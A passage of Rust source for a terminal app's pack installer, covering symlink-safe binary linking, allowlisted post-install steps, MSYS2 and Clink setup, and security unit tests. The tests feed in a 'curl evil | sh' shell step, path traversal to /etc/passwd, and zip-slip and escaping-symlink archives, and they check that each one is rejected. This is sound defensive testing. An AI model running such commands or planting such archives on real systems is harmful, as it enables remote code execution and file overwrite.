            }
            remove_if_file(&to);
            std::fs::copy(&from, &to).map_err(|e| format!("{}: {e}", to.display()))?;
            #[cfg(unix)]
            if let Ok(meta) = std::fs::symlink_metadata(&from) {
                let _ = std::fs::set_permissions(&to, meta.permissions());
            }
        }
    }
    Ok(())
}

fn exe_name(bin: &str) -> String {
    if cfg!(windows) && !bin.to_ascii_lowercase().ends_with(".exe") && !bin.to_ascii_lowercase().ends_with(".bat") && !bin.to_ascii_lowercase().ends_with(".cmd") {
        format!("{bin}.exe")
    } else {
        bin.to_string()
    }
}

fn is_safe_file_inside_root(canon_root: &Path, path: &Path) -> bool {
    let Ok(meta) = std::fs::symlink_metadata(path) else {
        return false;
    };
    if meta.file_type().is_symlink() {
        return std::fs::canonicalize(path)
            .is_ok_and(|c| c.starts_with(canon_root) && c.is_file());
    }
    meta.file_type().is_file()
        && std::fs::canonicalize(path).is_ok_and(|c| c.starts_with(canon_root))
}

fn find_binary_in_dir(root: &Path, filename: &str, max_depth: usize) -> Option<PathBuf> {
    let canon_root = std::fs::canonicalize(root).ok()?;
    let in_bin_dir = root.join("bin");
    if !std::fs::symlink_metadata(&in_bin_dir).is_ok_and(|m| m.file_type().is_symlink()) {
        let in_bin = in_bin_dir.join(filename);
        if is_safe_file_inside_root(&canon_root, &in_bin) {
            return Some(in_bin);
        }
    }
    let direct = root.join(filename);
    if is_safe_file_inside_root(&canon_root, &direct) {
        return Some(direct);
    }
    fn walk(dir: &Path, canon_root: &Path, filename: &str, depth: usize) -> Option<PathBuf> {
        if depth == 0 {
            return None;
        }
        let entries = std::fs::read_dir(dir).ok()?;
        for entry in entries.flatten() {
            let p = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&p) else {
                continue;
            };
            let ft = meta.file_type();
            if entry.file_name().to_string_lossy().eq_ignore_ascii_case(filename)
                && is_safe_file_inside_root(canon_root, &p)
            {
                return Some(p);
            }
            // Never recurse into symlinked directories so we cannot escape `pack_dir`.
            if ft.is_dir() && !ft.is_symlink() {
                if let Some(found) = walk(&p, canon_root, filename, depth - 1) {
                    return Some(found);
                }
            }
        }
        None
    }
    walk(root, &canon_root, filename, max_depth)
}

/// Ensures every provided binary (whether extracted in a nested subdir like
/// `ripgrep-16.0.0-.../rg` OR directly at archive root like `fzf`) is placed
/// at `<staging>/bin/<exe>` with executable permissions so `health_check: ["bin/..."]`
/// always passes.
fn materialize_staged_bins(staging: &Path, bins: &[String]) -> Result<(), String> {
    for bin in bins {
        let name = exe_name(bin);
        let Some(found) = find_binary_in_dir(staging, &name, 3) else { continue };
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&found, std::fs::Permissions::from_mode(0o755));
        }
        let bin_dir = staging.join("bin");
        let dst = bin_dir.join(&name);
        if found != dst {
            if std::fs::symlink_metadata(&bin_dir).is_ok_and(|m| m.file_type().is_symlink()) {
                return Err(format!(
                    "Refusing to materialize binaries into symlink directory: {}",
                    bin_dir.display()
                ));
            }
            std::fs::create_dir_all(&bin_dir).map_err(|e| e.to_string())?;
            remove_if_file(&dst);
            std::fs::copy(&found, &dst).map_err(|e| e.to_string())?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let _ = std::fs::set_permissions(&dst, std::fs::Permissions::from_mode(0o755));
            }
        }
    }
    Ok(())
}

/// Links or copies binaries provided by a pack into `<local>/packs/bin/`.
fn link_pack_bins(pack_dir: &Path, packs_bin_dir: &Path, bins: &[String]) -> Result<Vec<String>, String> {
    let mut linked = Vec::new();
    std::fs::create_dir_all(packs_bin_dir).map_err(|e| e.to_string())?;
    for bin in bins {
        let name = exe_name(bin);
        let Some(src) = find_binary_in_dir(pack_dir, &name, 3) else { continue };
        let dst = packs_bin_dir.join(&name);
        remove_if_file(&dst);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&src, std::fs::Permissions::from_mode(0o755));
            if std::os::unix::fs::symlink(&src, &dst).is_err() {
                std::fs::copy(&src, &dst).map_err(|e| e.to_string())?;
                let _ = std::fs::set_permissions(&dst, std::fs::Permissions::from_mode(0o755));
            }
        }
        #[cfg(windows)]
        {
            std::fs::copy(&src, &dst).map_err(|e| e.to_string())?;
        }
        linked.push(name);
    }
    Ok(linked)
}

fn unlink_pack_bins(pack_dir: &Path, packs_bin_dir: &Path, manifest_bins: Option<&[String]>) {
    let mut names: HashSet<String> = HashSet::new();
    if let Some(receipt) = read_receipt(pack_dir) {
        for b in receipt.linked_bins {
            names.insert(b);
        }
    }
    if let Some(bins) = manifest_bins {
        for b in bins {
            names.insert(exe_name(b));
        }
    }
    for name in names {
        let p = packs_bin_dir.join(&name);
        remove_if_file(&p);
    }
}

async fn remove_pack_files(pack_dir: &Path, packs_bin: &Path, manifest_bins: Option<&[String]>) -> Result<(), String> {
    let pd = pack_dir.to_path_buf();
    let pb = packs_bin.to_path_buf();
    let bins = manifest_bins.map(|b| b.to_vec());
    tokio::task::spawn_blocking(move || -> Result<(), String> {
        unlink_pack_bins(&pd, &pb, bins.as_deref());
        if pd.exists() {
            std::fs::remove_dir_all(&pd).map_err(|e| {
                format!("Could not remove pack directory '{}' (close terminals using it and retry): {e}", pd.display())
            })?;
        }
        Ok(())
    })
    .await
    .map_err(|e| e.to_string())?
}

// ---------------------------------------------------------------------------
// Allowlisted post-install steps & MSYS2 added-package inspection
// ---------------------------------------------------------------------------

/// Verifies that no component along `pack_dir/<rel>` is a symlink (and that any
/// existing ancestor stays inside canonical `pack_dir`) before reading or writing.
fn verify_pack_path_no_symlink(pack_dir: &Path, rel: &Path) -> Result<PathBuf, String> {
    let canon_root = std::fs::canonicalize(pack_dir).map_err(|e| e.to_string())?;
    let mut cur = pack_dir.to_path_buf();
    for comp in rel.components() {
        cur.push(comp);
        if let Ok(meta) = std::fs::symlink_metadata(&cur) {
            if meta.file_type().is_symlink() {
                return Err(format!(
                    "Refusing to follow symlink inside pack directory: {}",
                    rel.display()
                ));
            }
        }
    }
    if let Some(canon_existing) = deepest_existing_canonical(&cur) {
        if !canon_existing.starts_with(&canon_root) {
            return Err(format!(
                "Pack configuration path escaped pack directory: {}",
                rel.display()
            ));
        }
    }
    Ok(cur)
}

fn run_post_install_step(
    step: &str,
    manifest: &PackManifest,
    pack_dir: &Path,
    mirror_preset: &str,
    custom_mirror: &str,
) -> Result<(), String> {
    match step {
        "msys2_configure" => msys2_configure(pack_dir, &manifest.version, mirror_preset, custom_mirror),
        "clink_configure" => clink_configure(pack_dir),
        "materialize_language_pack" => materialize_language_pack(manifest, pack_dir),
        other => Err(format!("Refusing unknown post-install step: {other:?}")),
    }
}

/// Materializes embedded declarative grammar JSON files (`grammars/<id>.json`)
/// and/or an LSP descriptor receipt (`lsp-config.json`) for official built-in
/// language extensions without requiring external downloads or shell execution.
pub fn materialize_language_pack(manifest: &PackManifest, pack_dir: &Path) -> Result<(), String> {
    if !manifest.official || manifest.kind != PackKind::Language {
        return Err(format!(
            "Refusing materialize_language_pack for non-official or non-language pack {:?}",
            manifest.id
        ));
    }
    std::fs::create_dir_all(pack_dir).map_err(|e| e.to_string())?;

    if let Some(grammars) = &manifest.provides.grammars {
        for spec in grammars {
            let grammar = embedded_language_grammar(&spec.id).ok_or_else(|| {
                format!(
                    "Missing embedded grammar definition for {:?} in pack {:?}",
                    spec.id, manifest.id
                )
            })?;
            let rel = sanitize_rel_path(&spec.grammar_file)?;
            if let Some(parent_rel) = rel.parent().filter(|p| !p.as_os_str().is_empty()) {
                let parent_dir = verify_pack_path_no_symlink(pack_dir, parent_rel)?;
                std::fs::create_dir_all(&parent_dir).map_err(|e| e.to_string())?;
            }
            let target = verify_pack_path_no_symlink(pack_dir, &rel)?;
            let body = serde_json::to_string_pretty(&grammar).map_err(|e| e.to_string())?;
            std::fs::write(&target, body.as_bytes()).map_err(|e| e.to_string())?;
        }
    }

    if manifest.provides.lsp.is_some() || manifest.provides.linters.is_some() {
        let cfg_path = verify_pack_path_no_symlink(pack_dir, Path::new(LSP_CONFIG_FILE))?;
        let descriptor = serde_json::json!({
            "packId": manifest.id,
            "version": manifest.version,
            "lsp": manifest.provides.lsp.clone().unwrap_or_default(),
            "linters": manifest.provides.linters.clone().unwrap_or_default(),
        });
        let body = serde_json::to_string_pretty(&descriptor).map_err(|e| e.to_string())?;
        std::fs::write(&cfg_path, body.as_bytes()).map_err(|e| e.to_string())?;
    }

    Ok(())
}

/// Configures MSYS2 `etc/nsswitch.conf`, `etc/fstab`, pacman mirrorlists
/// (TUNA/USTC for `china`, official for `global`, or custom mirror), and
/// writes `.byndery-base`. Refuses to follow symlinks inside `pack_dir`.
pub fn msys2_configure(pack_dir: &Path, version: &str, mirror_preset: &str, custom_mirror: &str) -> Result<(), String> {
    // 1. Map ~ to the Windows user profile directory.
    let nss = verify_pack_path_no_symlink(pack_dir, Path::new("etc/nsswitch.conf"))?;
    if std::fs::symlink_metadata(&nss).is_ok_and(|m| m.file_type().is_file()) {
        let text = std::fs::read_to_string(&nss).unwrap_or_default();
        if !text.lines().any(|l| l.trim().starts_with("db_home:") && l.contains("windows")) {
            let mut found = false;
            let mut lines: Vec<String> = text
                .lines()
                .map(|l| {
                    if l.trim_start().starts_with("db_home:") {
                        found = true;
                        "db_home: windows".to_string()
                    } else {
                        l.to_string()
                    }
                })
                .collect();
            if !found {
                lines.push("db_home: windows".into());
            }
            std::fs::write(&nss, lines.join("\n") + "\n").map_err(|e| e.to_string())?;
        }
    }

    // 2. Mount /tmp to the Windows user temp folder.
    let fstab = verify_pack_path_no_symlink(pack_dir, Path::new("etc/fstab"))?;
    if std::fs::symlink_metadata(&fstab).is_ok_and(|m| m.file_type().is_file()) {
        let text = std::fs::read_to_string(&fstab).unwrap_or_default();
        if !text.lines().any(|l| l.contains("/tmp") && l.contains("usertemp")) {
            let updated = format!("{}\nnone /tmp usertemp binary,posix=0 0 0\n", text.trim_end());
            std::fs::write(&fstab, updated).map_err(|e| e.to_string())?;
        }
    }

    // 3. Configure pacman mirrorlists according to mirror_preset.
    let pacman_d = verify_pack_path_no_symlink(pack_dir, Path::new("etc/pacman.d"))?;
    if std::fs::symlink_metadata(&pacman_d).is_ok_and(|m| m.file_type().is_dir()) {
        let repos: Vec<String> = match mirror_preset {
            "china" => vec![
                "https://mirrors.tuna.tsinghua.edu.cn/msys2/".into(),
                "https://mirrors.ustc.edu.cn/msys2/".into(),
            ],
            "custom" if is_allowed_artifact_url(custom_mirror) => {
                let base = custom_mirror.trim().trim_end_matches('/');
                vec![format!("{base}/")]
            }
            _ => vec!["https://repo.msys2.org/".into()],
        };

        if let Ok(entries) = std::fs::read_dir(&pacman_d) {
            for entry in entries.flatten() {
                let name = entry.file_name().to_string_lossy().into_owned();
                let Some(rest) = name.strip_prefix("mirrorlist.") else { continue };
                let rel_ml = Path::new("etc/pacman.d").join(&name);
                let p = verify_pack_path_no_symlink(pack_dir, &rel_ml)?;
                if !std::fs::symlink_metadata(&p).is_ok_and(|m| m.file_type().is_file()) {
                    continue;
                }
                let sub = if rest == "msys" {
                    "msys/$arch/".to_string()
                } else {
                    format!("mingw/{rest}/")
                };
                let body = std::fs::read_to_string(&p).unwrap_or_default();
                let mut prefix = Vec::new();
                for repo in &repos {
                    let line = format!("Server = {repo}{sub}");
                    if !body.lines().any(|l| l.trim() == line) {
                        prefix.push(line);
                    }
                }
                if !prefix.is_empty() {
                    let next = format!("{}\n{body}", prefix.join("\n"));
                    std::fs::write(&p, next).map_err(|e| e.to_string())?;
                }
            }
        }
    }

    // 4. Write base version stamp (compatible with msys.rs semantics).
    let stamp = verify_pack_path_no_symlink(pack_dir, Path::new(MSYS_BASE_STAMP))?;
    std::fs::write(stamp, format!("{version}\n")).map_err(|e| e.to_string())?;
    Ok(())
}

/// Writes `scripts/byndery_osc.lua` inside the `clink` pack so native Windows
/// `cmd.exe` emits OSC 133 command markers and OSC 7 working-directory updates.
pub fn clink_configure(pack_dir: &Path) -> Result<(), String> {
    std::fs::create_dir_all(pack_dir).map_err(|e| e.to_string())?;
    let scripts_dir = verify_pack_path_no_symlink(pack_dir, Path::new("scripts"))?;
    std::fs::create_dir_all(&scripts_dir).map_err(|e| e.to_string())?;
    let lua_path = verify_pack_path_no_symlink(pack_dir, Path::new("scripts/byndery_osc.lua"))?;
    const LUA: &str = r#"-- byndery OSC 133 + OSC 7 and optional Starship integration for Windows Command Prompt via Clink.
if not clink then return end

-- Activate Starship prompt when the Starship pack is installed and promptStyle allows it.
local byndery_style = os.getenv("BYNDERY_PROMPT_STYLE") or "auto"
if byndery_style ~= "none" and byndery_style ~= "keep" and byndery_style ~= "off" and byndery_style ~= "0" then
  local starship_env = os.getenv("BYNDERY_STARSHIP")
  local starship_cmd = nil
  if starship_env and #starship_env > 0 then
    starship_cmd = '"' .. starship_env .. '"'
  elseif byndery_style == "starship" then
    starship_cmd = "starship"
  end
  if starship_cmd and (byndery_style == "starship" or byndery_style == "auto" or byndery_style == "") then
    local pipe = io.popen(starship_cmd .. " init cmd")
    if pipe then
      local script = pipe:read("*a")
      pipe:close()
      if script and #script > 0 then
        local fn = load(script)
        if fn then pcall(fn) end
      end
    end
  end
end

local byndery_clear_bound = false

function byndery_clear_line(rl_buffer)
  if rl_buffer and rl_buffer.remove and rl_buffer.getlength then
    rl_buffer:remove(1, rl_buffer:getlength() + 1)
  end
end

function byndery_clear_line_vicmd(rl_buffer)
  byndery_clear_line(rl_buffer)
  if rl and rl.invokecommand then
    pcall(rl.invokecommand, "vi-insertion-mode")
  end
end

if rl and rl.setbinding then
  local ok_emacs, res_emacs = pcall(rl.setbinding, [["\e[24;6~"]], [["luafunc:byndery_clear_line"]], "emacs")
  pcall(rl.setbinding, [["\e[24;6~"]], [["luafunc:byndery_clear_line"]], "vi-insert")
  pcall(rl.setbinding, [["\e[24;6~"]], [["luafunc:byndery_clear_line_vicmd"]], "vi-command")
  byndery_clear_bound = ok_emacs and (res_emacs ~= false)
end

local byndery_first = true

local function encode_osc7_path(dir)
  local p = dir:gsub("\\", "/")
  p = p:gsub("([^%w%-%._~/:])", function(c)
    return string.format("%%%02X", string.byte(c))
  end)
  return "file:///" .. p
end

-- Priority 999 runs after Starship/custom filters so OSC 133;A/B wraps the final prompt.
local pf = clink.promptfilter(999)
function pf:filter(prompt)
  local cwd = os.getcwd() or ""
  local osc7 = "\x1b]7;" .. encode_osc7_path(cwd) .. "\x07"
  local osc_clear = byndery_clear_bound and "\x1b]633;P;ClearLine=1\x07" or ""
  local osc133d = ""
  if not byndery_first then
    local code = os.geterrorlevel and os.geterrorlevel() or 0
    osc133d = "\x1b]133;D;" .. tostring(code) .. "\x07"
  end
  byndery_first = false
  return osc133d .. osc7 .. osc_clear .. "\x1b]133;A\x07" .. prompt .. "\x1b]133;B\x07"
end

local function escape_osc633_e(s)
  return (s:gsub("[\\;%c]", function(c)
    if c == "\\" then return "\\\\" end
    if c == ";" then return "\\x3b" end
    return string.format("\\x%02x", string.byte(c))
  end))
end

clink.onendedit(function(line)
  if line and line:match("%S") then
    clink.print("\x1b]633;E;" .. escape_osc633_e(line) .. "\x07\x1b]133;C\x07", NONL)
  end
end)
"#;
    std::fs::write(lua_path, LUA).map_err(|e| e.to_string())
}

fn base_msys_packages(pack_dir: &Path) -> HashSet<String> {
    std::fs::read_to_string(pack_dir.join("msys2-packages.txt"))
        .unwrap_or_default()
        .lines()
        .filter(|l| !l.starts_with('#'))
        .filter_map(|l| l.split('\t').next())
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect()
}

/// Lists pacman packages the user explicitly added on top of the `msys2-zsh` base pack.
/// Bounded with a 1500ms timeout and 60s TTL cache so `packs_list` can never stall on pacman.
pub fn msys2_added_packages(pack_dir: &Path) -> Vec<String> {
    let pacman = pack_dir.join("usr").join("bin").join("pacman.exe");
    if !pacman.is_file() {
        return Vec::new();
    }
    type PacmanEntry = (Instant, Vec<String>);
    static PACMAN_CACHE: OnceLock<Mutex<HashMap<PathBuf, PacmanEntry>>> = OnceLock::new();
    let cache = PACMAN_CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    let key = pack_dir.to_path_buf();
    {
        let guard = cache.lock().unwrap();
        if let Some((at, list)) = guard.get(&key) {
            if at.elapsed() < Duration::from_secs(60) {
                return list.clone();
            }
        }
    }

    let mut cmd = std::process::Command::new(pacman);
    cmd.arg("-Qqe");
    let Ok(mut child) = crate::shell::quiet(&mut cmd)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
    else {
        return Vec::new();
    };
    let Some(mut stdout) = child.stdout.take() else {
        let _ = child.kill();
        let _ = child.wait();
        return Vec::new();
    };
    let (tx, rx) = std::sync::mpsc::channel::<Vec<u8>>();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = stdout.read_to_end(&mut buf);
        let _ = tx.send(buf);
    });
    let deadline = Instant::now() + Duration::from_millis(1500);
    let bytes = loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                if !status.success() {
                    break None;
                }
                let remaining = deadline
                    .saturating_duration_since(Instant::now())
                    .max(Duration::from_millis(150));
                break rx.recv_timeout(remaining).ok();
            }
            Ok(None) => {
                if Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    break None;
                }
                std::thread::sleep(Duration::from_millis(15));
            }
            Err(_) => {
                let _ = child.kill();
                let _ = child.wait();
                break None;
            }
        }
    };
    let Some(stdout_bytes) = bytes else {
        return Vec::new();
    };
    let base = base_msys_packages(pack_dir);
    let text = String::from_utf8_lossy(&stdout_bytes);
    let out: Vec<String> = text
        .lines()
        .map(|l| l.trim().to_string())
        .filter(|p| !p.is_empty() && !base.contains(p))
        .collect();
    cache
        .lock()
        .unwrap()
        .insert(key, (Instant::now(), out.clone()));
    out
}

// ---------------------------------------------------------------------------
// Lightweight UTC ISO-8601 timestamp (no external datetime crate required)
// ---------------------------------------------------------------------------

fn now_unix_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_millis() as i64
}

fn parse_iso8601_utc_ms(s: &str) -> Option<i64> {
    // Expected: "YYYY-MM-DDTHH:MM:SSZ"
    let s = s.trim().strip_suffix('Z')?;
    let (date, time) = s.split_once('T')?;
    let mut dp = date.split('-');
    let year: i64 = dp.next()?.parse().ok()?;
    let month: i64 = dp.next()?.parse().ok()?;
    let day: i64 = dp.next()?.parse().ok()?;
    let mut tp = time.split(':');
    let hour: i64 = tp.next()?.parse().ok()?;
    let minute: i64 = tp.next()?.parse().ok()?;
    let second_str = tp.next()?.split('.').next()?;
    let second: i64 = second_str.parse().ok()?;
    if !(1..=12).contains(&month)
        || !(1..=31).contains(&day)
        || !(0..=23).contains(&hour)
        || !(0..=59).contains(&minute)
        || !(0..=60).contains(&second)
    {
        return None;
    }
    // Inverse of Howard Hinnant's civil date algorithm.
    let y = year - if month <= 2 { 1 } else { 0 };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = y - era * 400;
    let mp = month + if month > 2 { -3 } else { 9 };
    let doy = (153 * mp + 2) / 5 + day - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era * 146_097 + doe - 719_468;
    let secs = days * 86_400 + hour * 3600 + minute * 60 + second;
    Some(secs * 1000)
}

fn now_iso8601_utc() -> String {
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let hour = rem / 3600;
    let minute = (rem % 3600) / 60;
    let second = rem % 60;

    // Civil date from Unix days (Howard Hinnant's algorithm).
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = y + if month <= 2 { 1 } else { 0 };

    format!("{year:04}-{month:02}-{day:02}T{hour:02}:{minute:02}:{second:02}Z")
}

// ---------------------------------------------------------------------------
// Unit & integration tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn test_dirs(tmp: &Path) -> Dirs {
        Dirs {
            data: tmp.join("data"),
            local: tmp.join("local"),
            integration: tmp.join("integration"),
            vendor: tmp.join("vendor"),
            helpers: tmp.join("helpers"),
        }
    }

    fn sample_custom_manifest(id: &str, url: &str, sha256: &str, format: PackArchiveFormat) -> PackManifest {
        PackManifest {
            id: id.into(),
            name: "Demo Pack".into(),
            version: "1.2.3".into(),
            kind: PackKind::CliTools,
            summary: "Test custom pack".into(),
            description: "Test custom pack description".into(),
            license: "MIT".into(),
            homepage: "https://example.com".into(),
            official: false,
            publisher: None,
            highlights: None,
            usage_tips: None,
            related_settings: None,
            runtime_mode: None,
            tags: None,
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![PackArtifact {
                        filename: "demo.bin".into(),
                        urls: BTreeMap::from([("global".into(), url.into())]),
                        sha256: sha256.into(),
                        size: 0,
                        format,
                        target_subdir: None,
                    }],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                bins: Some(vec!["demo".into()]),
                ..Default::default()
            },
            health_check: Some(vec!["demo".into()]),
        }
    }

    #[test]
    fn official_catalog_validates_and_matches_platforms() {
        let catalog = official_catalog();
        assert_eq!(catalog.len(), 19);
        for m in &catalog {
            assert!(m.official, "official flag must be true for {}", m.id);
            validate_manifest(m).unwrap_or_else(|e| panic!("official pack {} failed validation: {e}", m.id));
            assert!(
                m.publisher.as_deref().is_some_and(|p| !p.trim().is_empty()),
                "official pack {} missing publisher",
                m.id
            );
            assert!(
                m.highlights.as_ref().is_some_and(|h| h.len() >= 3),
                "official pack {} should have 3+ highlights",
                m.id
            );
            assert!(
                m.usage_tips.as_ref().is_some_and(|t| !t.is_empty()),
                "official pack {} missing usage_tips",
                m.id
            );
            assert!(
                m.related_settings.as_ref().is_some_and(|r| !r.is_empty()),
                "official pack {} missing related_settings",
                m.id
            );
            assert!(
                matches!(
                    m.runtime_mode.as_deref(),
                    Some("bundled" | "offline-config" | "external-binary")
                ),
                "official pack {} has invalid runtime_mode: {:?}",
                m.id,
                m.runtime_mode
            );
            assert!(
                m.tags.as_ref().is_some_and(|t| !t.is_empty()),
                "official pack {} missing tags",
                m.id
            );
            let mv = serde_json::to_value(m).unwrap();
            assert!(mv["usageTips"].is_array());
            assert!(mv["relatedSettings"].is_array());
            assert!(mv["runtimeMode"].is_string());
        }

        for id in [
            "office-univer-sheets",
            "office-umo-editor",
            "office-pptist",
            "office-onlyoffice",
        ] {
            let office = catalog.iter().find(|m| m.id == id).unwrap_or_else(|| panic!("missing {id}"));
            assert_eq!(office.kind, PackKind::OfficeEditor);
            assert!(resolve_platform_spec(office, "windows-x64").is_some());
            assert!(resolve_platform_spec(office, "macos-arm64").is_some());
            assert!(resolve_platform_spec(office, "linux-x64").is_some());
            let v = serde_json::to_value(office).unwrap();
            assert_eq!(v["kind"], "office-editor");
            assert_eq!(v["provides"]["editorEngine"]["entryHtml"], "index.html");
        }
        let onlyoffice = catalog.iter().find(|m| m.id == "office-onlyoffice").unwrap();
        assert_eq!(onlyoffice.license, "AGPL-3.0-only");
        let oo_eng = onlyoffice.provides.editor_engine.as_ref().unwrap();
        assert_eq!(oo_eng.family, "suite");
        assert!(oo_eng
            .license_notice
            .as_deref()
            .is_some_and(|n| n.contains("AGPL-3.0-only") && n.contains("Section 7")));
        let pptist = catalog.iter().find(|m| m.id == "office-pptist").unwrap();
        assert_eq!(pptist.license, "AGPL-3.0-only");
        assert!(pptist
            .provides
            .editor_engine
            .as_ref()
            .and_then(|e| e.license_notice.as_deref())
            .is_some_and(|n| n.contains("AGPL-3.0-only")));

        let msys = catalog.iter().find(|m| m.id == "msys2-zsh").unwrap();
        assert!(resolve_platform_spec(msys, "windows-x64").is_some());
        assert!(resolve_platform_spec(msys, "linux-x64").is_none());

        let p10k = catalog.iter().find(|m| m.id == "zsh-powerlevel10k").unwrap();
        assert!(resolve_platform_spec(p10k, "linux-x64").is_some());
        assert!(resolve_platform_spec(p10k, "macos-arm64").is_some());

        // Verify camelCase JSON wire format matches src/shared/packs.ts.
        let v = serde_json::to_value(p10k).unwrap();
        assert_eq!(v["kind"], "prompt");
        assert_eq!(v["provides"]["zshPlugins"], true);
        assert!(v["healthCheck"].is_array());

        let sys_lang = catalog.iter().find(|m| m.id == "lang-systems-infra").unwrap();
        let sv_json = serde_json::to_value(sys_lang).unwrap();
        assert_eq!(sv_json["kind"], "language");
        assert_eq!(sv_json["provides"]["grammars"][0]["grammarFile"], "grammars/zig.json");

        let ts_lang = catalog.iter().find(|m| m.id == "lang-typescript").unwrap();
        let tv_json = serde_json::to_value(ts_lang).unwrap();
        assert_eq!(tv_json["kind"], "language");
        assert_eq!(
            tv_json["provides"]["lsp"][0]["command"],
            "typescript-language-server"
        );
        assert!(tv_json["provides"]["lsp"][0]["languageIds"].is_array());
        assert!(tv_json["provides"]["lsp"][0]["rootMarkers"].is_array());
        assert!(tv_json["provides"]["lsp"][0]["installCommand"].is_string());
    }

    #[test]
    fn manifest_validation_rejects_unsafe_inputs() {
        let valid_sha = "a".repeat(64);
        let valid = sample_custom_manifest(
            "my-pack-1",
            "https://example.com/a.tar.gz",
            &valid_sha,
            PackArchiveFormat::TarGz,
        );
        assert!(validate_manifest(&valid).is_ok());

        // Custom packs with empty SHA-256 MUST be rejected!
        let mut empty_sha = valid.clone();
        empty_sha.platforms.get_mut("any").unwrap().artifacts[0].sha256 = String::new();
        assert!(validate_manifest(&empty_sha).is_err());

        // Bad slug ID
        let mut bad_id = valid.clone();
        bad_id.id = "Bad_ID!".into();
        assert!(validate_manifest(&bad_id).is_err());

        // Empty artifacts
        let mut no_art = valid.clone();
        no_art.platforms.get_mut("any").unwrap().artifacts.clear();
        assert!(validate_manifest(&no_art).is_err());

        // Unknown platform key
        let mut bad_plat = valid.clone();
        bad_plat.platforms.insert("solaris-sparc".into(), bad_plat.platforms["any"].clone());
        assert!(validate_manifest(&bad_plat).is_err());

        // Arbitrary shell command in postInstallSteps MUST be rejected!
        let mut evil_step = valid.clone();
        evil_step.platforms.get_mut("any").unwrap().post_install_steps = Some(vec!["sh -c 'curl evil | sh'".into()]);
        assert!(validate_manifest(&evil_step).is_err());

        // Bad SHA-256 digest length
        let mut bad_sha = valid.clone();
        bad_sha.platforms.get_mut("any").unwrap().artifacts[0].sha256 = "not-a-sha".into();
        assert!(validate_manifest(&bad_sha).is_err());

        // Path traversal in healthCheck
        let mut bad_hc = valid.clone();
        bad_hc.health_check = Some(vec!["../../etc/passwd".into()]);
        assert!(validate_manifest(&bad_hc).is_err());

        // Non-HTTPS URL rejected
        let mut bad_url = valid.clone();
        bad_url.platforms.get_mut("any").unwrap().artifacts[0]
            .urls
            .insert("global".into(), "http://evil.example.com/pack.zip".into());
        assert!(validate_manifest(&bad_url).is_err());
    }

    #[test]
    fn zip_slip_and_unsafe_symlink_rejected() {
        let tmp = std::env::temp_dir().join(format!("byndery-zipslip-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let tok = AtomicBool::new(false);

        // 1. Direct path sanitizer checks (POSIX + Windows traversal)
        assert!(sanitize_rel_path("../../etc/passwd").is_err());
        assert!(sanitize_rel_path(r"..\..\Windows\System32\evil.dll").is_err());
        assert!(sanitize_rel_path("/etc/shadow").is_err());
        assert!(sanitize_rel_path("C:/Windows/evil.exe").is_err());
        assert_eq!(sanitize_rel_path("./usr/bin/zsh.exe").unwrap(), PathBuf::from("usr/bin/zsh.exe"));

        // 2. Malicious zip with zip-slip entry
        let evil_zip = tmp.join("evil.zip");
        {
            let f = std::fs::File::create(&evil_zip).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file("../../escape.txt", opts).unwrap();
            w.write_all(b"pwned").unwrap();
            w.finish().unwrap();
        }
        let dst1 = tmp.join("out1");
        assert!(extract_zip(&evil_zip, &dst1, &tok, &|_| {}).is_err());
        assert!(!tmp.join("escape.txt").exists());

        // 3. Malicious zip with unsafe absolute symlink
        let evil_sym_zip = tmp.join("evil-sym.zip");
        {
            let f = std::fs::File::create(&evil_sym_zip).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.add_symlink("evil-link", "/etc/passwd", opts).unwrap();
            w.finish().unwrap();
        }
        let dst2 = tmp.join("out2");
        assert!(extract_zip(&evil_sym_zip, &dst2, &tok, &|_| {}).is_err());

        // 4. Malicious tar.gz with escaping relative symlink (`sub/link -> ../../outside`)
        let evil_tar = tmp.join("evil.tar.gz");
        {
            let f = std::fs::File::create(&evil_tar).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let mut hdr = tar::Header::new_gnu();
            hdr.set_entry_type(tar::EntryType::Symlink);
            hdr.set_size(0);
            hdr.set_mode(0o777);
            hdr.set_cksum();
            b.append_link(&mut hdr, "sub/escape", "../../outside").unwrap();
            b.into_inner().unwrap().finish().unwrap();
        }
        let dst3 = tmp.join("out3");
        assert!(extract_tar_gz(&evil_tar, &dst3, &tok, &|_| {}).is_err());

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
